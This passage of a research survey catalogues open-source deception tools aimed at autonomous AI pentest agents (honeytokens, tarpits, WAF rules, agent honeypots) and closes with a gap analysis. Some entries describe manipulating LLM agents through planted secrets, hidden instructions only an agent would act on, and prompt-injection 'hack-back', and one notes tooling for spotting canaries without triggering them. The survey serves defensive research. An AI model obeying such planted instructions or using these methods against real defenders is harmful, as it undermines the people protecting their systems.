- Canarytokens: https://github.com/thinkst/canarytokens, licence NOASSERTION, Python, 2,344 stars, last push 2026-12-08; self-host via https://github.com/thinkst/canarytokens-docker (BSD-3-Clause, 683 stars). — [canarytokens](https://github.com/thinkst/canarytokens)
- OpenCanary: https://github.com/thinkst/opencanary, BSD-3-Clause, Python, 3,210 stars, last push 2026-12-11; modular multi-service honeypot daemon. — [opencanary](https://github.com/thinkst/opencanary)
- honeyλ: serverless fake HTTP endpoints as URL honeytokens on AWS Lambda; GPL-3.0, 527 stars, last push 2026-09-18. — [honeyLambda](https://github.com/0x4D31/honeyLambda)
- Known weakness: tooling exists to spot Canarytokens in Office and PDF files without triggering them. — [CanaryTokenScanner](https://github.com/0xNslabs/CanaryTokenScanner)
- Decoy `.env` and credential files, honey AWS keys, honey Entra ID users and apps, decoy Key Vault/storage/SQL, each with Sentinel, Splunk, Elastic and OpenSearch rules, randomised per install. — [agentic-attack-detections](https://github.com/ThreatDefence/agentic-attack-detections)
- Fake `/.env`, `/.git/config`, `/.aws/credentials`, `/robots.txt` and `/swagger.json` used as entry bait, with an OpenAPI 3.0 registry as the decoy hub. — [tokensink](https://github.com/lennartschoch/tokensink)
- Per-session watermarked `/AGENTS.md`, `/CLAUDE.md`, `/.cursorrules`, fake cloud metadata credentials and decoy rows. — [AgentCapture](https://github.com/Tcotl/AgentCapture)
- Hidden per-session HMAC-signed registration ticket that only an LLM agent would act on. — [Drosera](https://github.com/rod-trent/Drosera)
- nginx drop-in trap serving fake secrets to scanners and AI crawlers (ISC, 9 stars, 2026-12-04); JS-server bot trap with fake WordPress pages, honeypot credentials and slow-drip responses for Workers/Deno/Bun (MIT, 19 stars, 2026-10-23). — [flyswatter](https://github.com/acidvegas/flyswatter), [web-tarpit](https://github.com/crumrine/web-tarpit)
- Fake SSO/IdP references in user-generated content harvest credentials from pentest agents. — [Troopers 26](https://troopers.de/troopers26/talks/fb8paj/)
- Agents treat planted secrets as real: ARTEX reported a fake secret as genuine in 30 of 120 tasks. — [arXiv 2611.07611](https://arxiv.org/abs/2611.07611)
- Canary tooling for the opposite direction (protecting LLM apps): Vigil (Apache-2.0, 513 stars, last push 2024-01-31, stale) and Rebuff (archived). — [vigil-llm](https://github.com/deadbits/vigil-llm), [awesome-ai-cyber-deception](https://github.com/Cyreslab-AI/awesome-ai-cyber-deception)

### Inferences
- A honeytoken's value against agents is high because agents exhaustively try found credentials; the weakness is that a canary only tells you after the fact and does nothing if the agent never needs the bait.
- Fixed bait content becomes a signature. Projects that randomise per install or per session (agentic-attack-detections, LABYRINTH, AgentCapture, tokensink's Host-adaptive naming) are responding to that.

### Gaps
- No open-source project was found that uses `llms.txt` as a trap; one GitHub search for it returned only an unrelated research honeypot ([HotPot](https://github.com/kvviingu/HotPot), 0 stars).
- No standalone "decoy OpenAPI spec generator" tied to a real API's schema was found; tokensink's registry is generic.
- Which Canarytoken types are most effective against agents was not researched.

## 5. Classic web tarpits and deception middleware that could be repurposed

### Takeaway
Classic tooling is healthy and maintained (fail2ban, CrowdSec, Coraza, ModSecurity, CRS, BunkerWeb) but it blocks or bans; it does not deceive. None of the mainstream WAFs was found to ship agent-specific deception, though agent signatures for them now exist as third-party rule packs.

### Cited Findings

| Project | Repo | Licence | Language | Stars / last push | Model | What it does |
|---|---|---|---|---|---|---|
| endlessh | https://github.com/skeeto/endlessh | Unlicense | C | 8,613 / 2024-06-03 | Standalone | SSH tarpit, endless slow banner |
| endlessh-go | https://github.com/shizunge/endlessh-go | GPL-3.0 | Go | 1,475 / 2026-12-16 | Standalone | Same, with Prometheus metrics |
| tarssh | https://github.com/Freaky/tarssh | MIT | Rust | 137 / 2025-11-04 | Standalone | SSH tarpit |
| HellPot | https://github.com/yunginnanet/HellPot | MIT | Go | 1,179 / 2025-12-19 | Standalone HTTP | Endless Markov stream |
| http-tarpit | https://github.com/die-net/http-tarpit | Apache-2.0 | Go | 66 / 2022-06-28 | Standalone | HTTP tarpit, unmaintained |
| LaBrea (fork) | https://github.com/Hirato/LaBrea | GPL-2.0 | C | 76 / 2012-02-28 | Network | Historic TCP tarpit, unmaintained |
| Portspoof | https://github.com/drk1wi/Portspoof | GPL-3.0 | C++ | 2,430 / 2026-08-26 | Host | Fake open ports and service banners |
| fail2ban | https://github.com/fail2ban/fail2ban | NOASSERTION | Python | 19,275 / 2026-12-17 | Host daemon | Log-driven bans |
| CrowdSec | https://github.com/crowdsecurity/crowdsec | MIT | Go | 16,148 / 2026-12-16 | Agent + bouncers | IDS/IPS, WAF, bot detection, crowdsourced blocklist |
| Coraza | https://github.com/corazawaf/coraza | Apache-2.0 | Go | 4,119 / 2026-12-17 | Library / proxy plugin | ModSecurity-compatible WAF |
| ModSecurity | https://github.com/owasp-modsecurity/ModSecurity | Apache-2.0 | C++ | 9,918 / 2026-12-14 | Web server module | WAF engine |
| OWASP CRS | https://github.com/coreruleset/coreruleset | Apache-2.0 | rules | 3,413 / 2026-12-17 | Rule set | Generic attack detection |
| BunkerWeb | https://github.com/bunkerity/bunkerweb | AGPL-3.0 | Python | 11,408 / 2026-12-16 | Reverse proxy | WAF |
| SNARE / TANNER | https://github.com/mushorg/snare, https://github.com/mushorg/tanner | GPL-3.0 | Python | 489 / 2024-06-10; 236 / 2024-08-19 | Standalone | Web app honeypot + response engine, stale |
| qeeqbox honeypots | https://github.com/qeeqbox/honeypots | AGPL-3.0 | Python | 989 / 2025-12-03 | Package | 30 low-interaction honeypots |

- Third-party agent signatures for existing WAFs and IDS exist: WAF rules for Cloudflare, AWS WAF and Azure WAF, Suricata, Zeek, Sigma, and Wazuh rules maintained by SOCFortress. The authors state a WAF adds edge blocking and does not replace detection. — [agentic-attack-detections](https://github.com/ThreatDefence/agentic-attack-detections)
- ModSecurity-format rules for one agent framework ship in a small kit. — [vulnerator-detection-kit](https://github.com/BLuef0x27/vulnerator-detection-kit)
- Agent-specific projects expose integration points for classic stacks: AgentCapture has an "Edge Decision API" returning allow / challenge / block / steer for gateways and WAFs; tokensink documents routing probe paths from Caddy, Nginx, Traefik or Cloudflare. — [AgentCapture](https://github.com/Tcotl/AgentCapture), [tokensink](https://github.com/lennartschoch/tokensink)
- Finch is a fingerprint-aware TLS reverse proxy that can route suspect clients to decoys such as Galah. — [finch](https://github.com/0x4D31/finch), [awesome-ai-cyber-deception](https://github.com/Cyreslab-AI/awesome-ai-cyber-deception)

### Inferences
- The realistic repurposing pattern is "classic detector decides, deception backend answers": WAF or CrowdSec scenario flags the client, the reverse proxy steers it to a tarpit instead of returning 403. The building blocks exist separately; no maintained project packages them for Coraza or CrowdSec.
- Slow-drip tarpits (endlessh style) have limited value against agents: tool calls have timeouts and the agent's cost is tokens, not wall-clock time. That is why the 2026 projects measure token burn.
- Banning by IP (fail2ban, CrowdSec) is weak against cloud-hosted agents with rotating egress, though this was not measured in any source read.

### Gaps
- No evidence was found of official ModSecurity/Coraza/CRS "decoy" or honeytrap rule sets aimed at AI agents; CRS's own content was not inspected.
- CrowdSec scenarios or blocklists for AI pentest agents were not searched for.

## 6. Is any open-source project specifically marketed as protection against AI pentesting agents?

### Takeaway
Yes, since roughly September 2026, but they are young and mostly name open-source frameworks (ARTEX, Strix, PentAGI, Shannon, HexStrike, PentestGPT, CAI). No project was found that claims to stop commercial agents such as XBOW.

### Cited Findings
- Projects that name specific attack agents in their description or README: Mazetrix ("Artex, Strix, PentAGI", README adds Shannon) — [mazetrix](https://github.com/misecx/mazetrix); AgentCapture (HexStrike AI, Strix, PentAGI among 31 fingerprints) — [AgentCapture](https://github.com/Tcotl/AgentCapture); DecoyShield (PentestGPT, AutoGPT, LangChain agents) — [DecoyShield](https://github.com/lunayue0917-max/DecoyShield); ArtexPot (ARTEX only) — [ArtexPot](https://github.com/NebuSec/ArtexPot); agentic-attack-detections (ARTEX, Cairn, PentAGI, HexStrike, CyberStrikeAI, Strix, Shannon, PentestGPT, CAI and more) — [agentic-attack-detections](https://github.com/ThreatDefence/agentic-attack-detections); LABYRINTH (tests against PentAGI, PentestAgent, Strix) — [Labyrinth](https://github.com/DaxxSec/Labyrinth).
- Projects marketed generically at "AI pentest agents": tokensink, agent-tarpit, Honai, MirageGate. — [tokensink](https://github.com/lennartschoch/tokensink), [agent-tarpit](https://github.com/Tenrion618/agent-tarpit), [Honai](https://github.com/R2-official/Honai), [MirageGate](https://github.com/ejames-dev/MirageGate)
- Scale of the attacker side for context (GitHub, 2026-12-17): Strix 80,833 stars (Apache-2.0); Shannon 54,698 (AGPL-3.0); PentestGPT 16,937 (MIT); HexStrike AI 14,552 (MIT); CAI 9,899, archived, last push 2026-08-22. — [strix](https://github.com/usestrix/strix), [shannon](https://github.com/KeygraphHQ/shannon), [PentestGPT](https://github.com/GreyDGL/PentestGPT), [hexstrike-ai](https://github.com/0x4m4/hexstrike-ai), [cai](https://github.com/aliasrobotics/cai)
- By stars, the largest defensive projects aimed at attack agents are agentic-attack-detections (2,230) and ArtexPot (1,564), both created in the last four weeks. — [agentic-attack-detections](https://github.com/ThreatDefence/agentic-attack-detections), [ArtexPot](https://github.com/NebuSec/ArtexPot)
- Published evaluations show deception reduces but does not eliminate agent success: 95.8% to 79.2% (AgentTrap); 26/40 to 5/40 for a frontier-model attacker (Gingerbread House). — [arXiv 2610.02869](https://arxiv.org/abs/2610.02869), [arXiv 2611.07611](https://arxiv.org/abs/2611.07611)

### Inferences
- Defensive open source lags offensive open source by one to two orders of magnitude in adoption.
- Naming a framework in the README is marketing unless backed by a test; only ArtexPot, LABYRINTH (test harness), agent-tarpit (one local model) and the two arXiv papers report runs against actual agents.

### Gaps
- No search hit mentioned XBOW in any defensive project. Absence in GitHub search is not proof that none exists.
- Star counts for very new repos can be inflated and were not sanity-checked.

## 7. Gap analysis: what does not yet exist in open source for stopping autonomous pentest agents

### Takeaway
What exists is either crawler-grade (mazes, proof of work), research-grade (hack-back demos with legal caveats), or signature-grade (rules for known open-source frameworks). Missing is a production-safe, framework-agnostic, application-aware layer that detects an agent by behaviour and degrades it without touching real users or authorised scanners.

### Cited Findings
- Signatures depend on attacker cooperation: most frameworks leave the User-Agent empty or configurable. — [vulnerator-detection-kit](https://github.com/BLuef0x27/vulnerator-detection-kit)
- Detection rules fire on authorised assessments too and require allow-listing. — [vulnerator-detection-kit](https://github.com/BLuef0x27/vulnerator-detection-kit)
- Prompt injection as the mechanism is decaying: 0/8 against ARTEX; Mantis' author flags hack-back as likely ineffective on modern models. — [NebuSec](https://nebusec.ai/research/artexpot/), [project_mantis](https://github.com/pasquini-dario/project_mantis)
- Application-aware deception (honeypot planned from the app's source, attackers routed to a shadow copy) is published only as a paper with no repository. — [arXiv 2611.07611](https://arxiv.org/abs/2611.07611)
- Stateful deception tied to the protected application (AgentTrap) also has no listed code and achieved a modest reduction. — [arXiv 2610.02869](https://arxiv.org/abs/2610.02869)
- The strongest results are licence-restricted (ArtexPot, PolyForm Noncommercial) or unlicensed (Mantis, Palisade). — [ArtexPot](https://github.com/NebuSec/ArtexPot), [project_mantis](https://github.com/pasquini-dario/project_mantis), [llm-honeypot](https://github.com/PalisadeResearch/llm-honeypot)
- Agent tarpit benchmarks use a single local model and the author's own script, not real frameworks. — [agent-tarpit](https://github.com/Tenrion618/agent-tarpit)
- Even Cloudflare's closed-source maze generates content unrelated to the protected site's structure. — [Cloudflare blog](https://blog.cloudflare.com/ai-labyrinth/)

### Inferences
Not found in open source as of 2026-12-17:

1. Behavioural agent detection for HTTP/API traffic that is independent of framework signatures (inter-request timing, tool-burst sequences, reasoning-shaped exploration), packaged as a reusable library or proxy module. AgentCapture's risk engine and agentic-attack-detections' `behaviors/` are the nearest, unvalidated.
2. Schema-aware API deception: decoy endpoints, objects and IDs generated from the real OpenAPI/GraphQL schema so that BOLA/IDOR and business-logic probing lands on plausible fakes. All existing decoys are generic (`.env`, Actuator, WordPress, a stock SQLi).
3. A maintained implementation of shadow-copy routing (confirmed attacker gets an isolated replica).
4. Mainstream WAF integration: no Coraza, ModSecurity/CRS, CrowdSec or BunkerWeb plugin was found that steers flagged agents to deception instead of blocking.
5. An independent benchmark of defences against current agents (Strix, Shannon, XBOW-class, frontier models), measuring attacker cost, real-target compromise and false positives on humans. Every number today is self-reported on small samples.
6. Defences shown to work against commercial or frontier-model agents that ignore injected instructions and sandbox their tooling; artifact traps exploit sloppy sandboxing, which the vendors' own mitigation list would close.
7. A way to tell authorised AI pentests from hostile ones (signed scanner identity, allow-list protocol) so deception does not sabotage a customer's own testing.
8. Production-safe middleware for common stacks (Express, FastAPI, Django, Next.js) with permissive licences and real adoption; DecoyShield (3 stars) and antlion are the only middleware-shaped attempts.
9. Accessibility and SEO-safe hidden-content techniques: hidden text and instruction canaries risk affecting screen readers, search indexing and legitimate assistants; no project documents testing for this.
10. Legal-safe active response: nothing between "passive canary" and "remote code execution on the attacker".

### Gaps
- This gap list is derived from GitHub search, one awesome-list and about twenty sources in one session; non-GitHub forges (Codeberg, GitLab, self-hosted) and Chinese-language ecosystems, where ARTEX forks and AgentCapture-style platforms are active, were covered thinly.
- Commercial products (deception vendors, bot management) were out of scope and may already cover items 1 to 4 in closed source.
- Hacker News / Lobsters threads were not read directly.
